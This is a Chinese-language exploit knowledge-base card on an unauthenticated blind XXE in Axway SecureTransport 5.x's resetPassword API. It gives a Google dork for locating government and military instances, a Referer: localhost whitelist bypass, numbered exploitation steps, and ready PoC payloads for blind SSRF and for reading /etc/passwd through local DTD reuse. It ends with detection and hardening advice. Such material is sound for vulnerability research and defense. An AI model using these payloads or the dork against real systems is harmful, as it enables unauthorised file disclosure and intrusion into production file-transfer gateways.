---
id: web-generic-xxe-axway-securetransport-resetpassword-blind-xxe
title: 'Axway SecureTransport 5.x /api/v1.0/myself/resetPassword 未授权盲 XXE：login.js 前端拼 XML、Referer: localhost 绕白名单，JAXB/SAX 错误信息确认实体解析后走盲 SSRF 与本地 DTD 复用'
type: scenario
domain: web
path: web/generic/xxe
technique: axway-securetransport-resetpassword-xml-blind-xxe
tags:
- xxe
- blind-xxe
- xml-injection
- axway
- securetransport
- referer
- whitelist-bypass
- java
- jaxb
- error-based-xxe
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
affected_versions: 5.x（原文推文标题：Axway SecureTransport 5.x Unauthenticated XML Injection / XXE 0day；截图响应头测试目标 SecureTransport 5.2.1 build 1755）
verification:
  verified_by: verifier-V1291
  verified_at: '2026-12-15T05:52:03+08:00'
  notes: 已对照原文与全部9张图片核对：login.js 前端拼 XML POST /api/v1.0/myself/resetPassword（图01 推文标题 5.x、图02 Google dork 命中 gov/mil）、Referer 白名单错误（图03）、空 body UnmarshalException Premature end of file（图04）、<test> 报 expected <{}resetPassword>（图05）、<resetPassword/> 报 email may not be null（图06）、合法 XML 204（图07）、外部实体 + 未声明实体报错（图08）、盲 SSRF 204（图09）均与卡片一致；affected_versions 取原文推文标题 5.x（截图 5.2.1 build 1755 为测试目标）保持原值；无 CTF 比赛名；无 sources 字段；domain=web 与 path 首段一致；dedup 仅自身与其它产品/通用 XXE 卡，非同链；dup-scan 未涉及；Billion Laughs DoS 已按规则排除未建卡。
url: /docs/web/generic/xxe/web-generic-xxe-axway-securetransport-resetpassword-blind-xxe/
draft: false
kb_aliases:
- Axway SecureTransport XXE
- Axway SecureTransport Login
- SecureTransport resetPassword 盲 XXE
- /api/v1.0/myself/resetPassword
- SecureTransport XML 注入
- Referer localhost 绕过白名单
---

## 一句话结论

Axway SecureTransport（MFT 网关）登录页 `login.js` 用字符串拼接构造 XML 并 POST 到 `/api/v1.0/myself/resetPassword`（`Content-Type: application/xml`，`<resetPassword><email>…</email></resetPassword>`）。即使 UI 上“忘记密码”被禁用，该接口仍匿名可访问：直接请求报 `Referer header doesn't match the white-list.`，加 `Referer: localhost` 即可绕过。接口用 JAXB/SAX 解析 XML——空 body 报 `UnmarshalException / SAXParseException: Premature end of file`、`<test>` 报 expected element `<{}resetPassword>`、合法 `<resetPassword><email>…</email></resetPassword>` 返回 204。据此用错误信息盲判：声明 `<!ENTITY exists SYSTEM "file:///">` 并引用未声明实体触发 `The entity "doesnt" was referenced, but not declared.` 证明外部实体被解析（盲 XXE）；在无回显且出网被防火墙阻断时，用盲 SSRF（`http://localhost/...`）与本地 DTD 复用（fontconfig `fonts.dtd` 重定义 `%expr`）做利用。

## 原理

- **前端泄露的攻击面**：`login.js` 中
  ```js
  var parameters = "<resetPassword><email>" + userEmail + "</email></resetPassword>";
  $.ajax({ url : "/api/v1.0/myself/resetPassword", type : 'POST',
           contentType : 'application/xml', data : parameters, cache : false, ... });
  ```
  接口接收 XML 并反序列化为 `resetPassword` 对象，无需登录即可调用；管理员的“禁用忘记密码”只是前端 UI 层面，API 仍可达。
- **Referer 白名单靠头判断**：未带/带错 Referer 时响应 XML 错误 `<msg>Referer header doesn't match the white-list.</msg>`；服务端只比对 Referer 头，可伪造 `Referer: localhost` 绕过。
- **解析器指纹（错误回显）**：POST 空 body → `javax.xml.bind.UnmarshalException - with linked exception: [org.xml.sax.SAXParseException; Premature end of file.]`；POST `<test>` → `unexpected element (uri:"", local:"test"). Expected elements are <{}resetPassword>`；POST `<resetPassword/>` → `validationErrors: ["email may not be null"]`；带 `<email>` 的完整 XML → `HTTP/1.1 204 No Content`（无回显）。
- **盲 XXE 确认**：`<!DOCTYPE resetPassword [<!ENTITY exists SYSTEM "file:///">]>` 且 email 引用 `&exists;&doesnt;` → `The entity "doesnt" was referenced, but not declared.`。外部实体/DTD 声明被处理（若禁用会抛别的异常），结合“204 无内容回显”即为盲 XXE。
- **利用约束**：接口不回显解析结果；目标有防火墙阻断一切出站请求（无法用外部 DTD/DNS 外带）；无 license 无法白盒。因此走两类无外带利用：盲 SSRF（`SYSTEM "http://localhost/…"` 让解析器请求内网/本地 URL，靠响应差异侧信道判断）或本地 DTD 复用（引用本机已有 `.dtd`，重定义其参数实体把 `file://` 内容嵌进报错实体，误差消息带回文件内容）。
- **为什么成立**：XML 解析器允许 DOCTYPE/外部实体（默认 JAXB 未禁用），且错误信息原样返回客户端。

## 触发条件

- 目标暴露 Axway SecureTransport Login 的 `/api/v1.0/myself/resetPassword`（匿名可用）。
- 可设置请求头（Burp 等），能用 `Referer: localhost` 过白名单。
- 目标 XML 解析器允许 DOCTYPE/外部实体（默认 JAXB/SAX 配置）。
- 出网被阻断时需配合盲 SSRF/本地 DTD 复用；有已知本地 DTD 路径更佳。

## 利用步骤

1. 用 Google dork 找目标，如 `intitle:"Axway SecureTransport" "Login" (site:mil OR site:gov)`（原文示例，命中多家 gov/mil 组织）。
2. 读登录页源码 `login.js`，得到 XML 请求模板（`<resetPassword><email>` 与 `/api/v1.0/myself/resetPassword`）。
3. 发 GET/POST 观察 `Referer header doesn't match the white-list.`，在请求加 `Referer: localhost` 绕过。
4. 依次发空 body、`<test>`、`<resetPassword/>`、`<resetPassword><email>x</email></resetPassword>`，利用 JAXB/SAX 报错确认元素结构与 204 无回显。
5. 加 `<!DOCTYPE>` 与外部实体 + 未声明实体引用，触发 `The entity "doesnt" was referenced, but not declared.` 确认盲 XXE。
6. 无回显/无出网：用盲 SSRF payload 探测内网（`http://localhost/...`），或用本地 DTD 复用 payload（如 `/usr/share/xml/fontconfig/fonts.dtd`）把 `/etc/passwd` 嵌进错误消息读回。

## PoC

确认 XML 解析（204）：

```http
POST /api/v1.0/myself/resetPassword HTTP/1.1
Host: target
Referer: localhost
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<resetPassword>
    <email>lol@lol.lol</email>
</resetPassword>
```

盲 XXE 确认（未声明实体报错说明 DTD/外部实体被解析）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE resetPassword [
<!ENTITY exists SYSTEM "file:///">
]>
<resetPassword>
    <email>&exists;&doesnt;</email>
</resetPassword>
```

盲 SSRF：

```xml
<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<!DOCTYPE resetPassword [
<!ENTITY ssrf SYSTEM "http://localhost/SOMETHING_I_WISH_I_KNEW_EXISTED?NEW_PASSWORD=1337" >
]>
<resetPassword>
<email>&ssrf;</email>
</resetPassword>
```

本地 DTD 复用（fontconfig fonts.dtd，错误消息带回文件内容）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE resetPassword [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">
<!ENTITY % expr 'aaa)>
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///abcxyz/%file;'>">
%eval;
%error;
<!ELEMENT aa (bb'>
    %local_dtd;
]>
<resetPassword></resetPassword>
```

## 变体与关联

- 关联：[[web-generic-xxe-local-dtd-error-based]]（本地 DTD 重定义 + 报错回显的通用手法）、[[web-generic-xxe-oob-exfil]]（有出网时的 OOB 外带）、[[web-generic-xxe-inband-file-read-default-insecure]]（有回显时的带内读文件）、[[web-generic-xxe-reflected-xml-ssrf-internal-service]]（XXE 盲 SSRF）。
- 变体：`Referer: localhost` 白名单绕过（同类只信头部的鉴权在其它产品也可试）；错误回显通道用 JAXB 异常做布尔/盲判。
- 原文还演示了 Billion Laughs（暴力实体扩展）DoS payload——属 DoS，不纳入本库场景。
- 边界：无回显 + 防火墙阻断出网时只能盲打；原文未测试 http/ftp/gopher/file 等受限 URI handler；无 license 无法白盒审计更深的内部映射。

## 检测与防御

- 检测：请求体含 `<!DOCTYPE`/`<!ENTITY`/`SYSTEM` 的 `/api/v1.0/myself/resetPassword` 访问；`Referer: localhost` 等伪造白名单头的请求；响应中出现 `javax.xml.bind.UnmarshalException`/`SAXParseException`/`The entity ... was referenced, but not declared` 等解析异常回显；主机出站被拦截的连接尝试。
- 防御：JAXB/SAX 解析禁用 DOCTYPE 与外部实体（`FEATURE_SECURE_PROCESSING`、disallow-doctype-decl）；异常统一包装、不回显解析错误原文；对 resetPassword 接口加真正的服务端鉴权/限流（不能只靠 Referer 头白名单）；升级到修复版本；出站最小化。
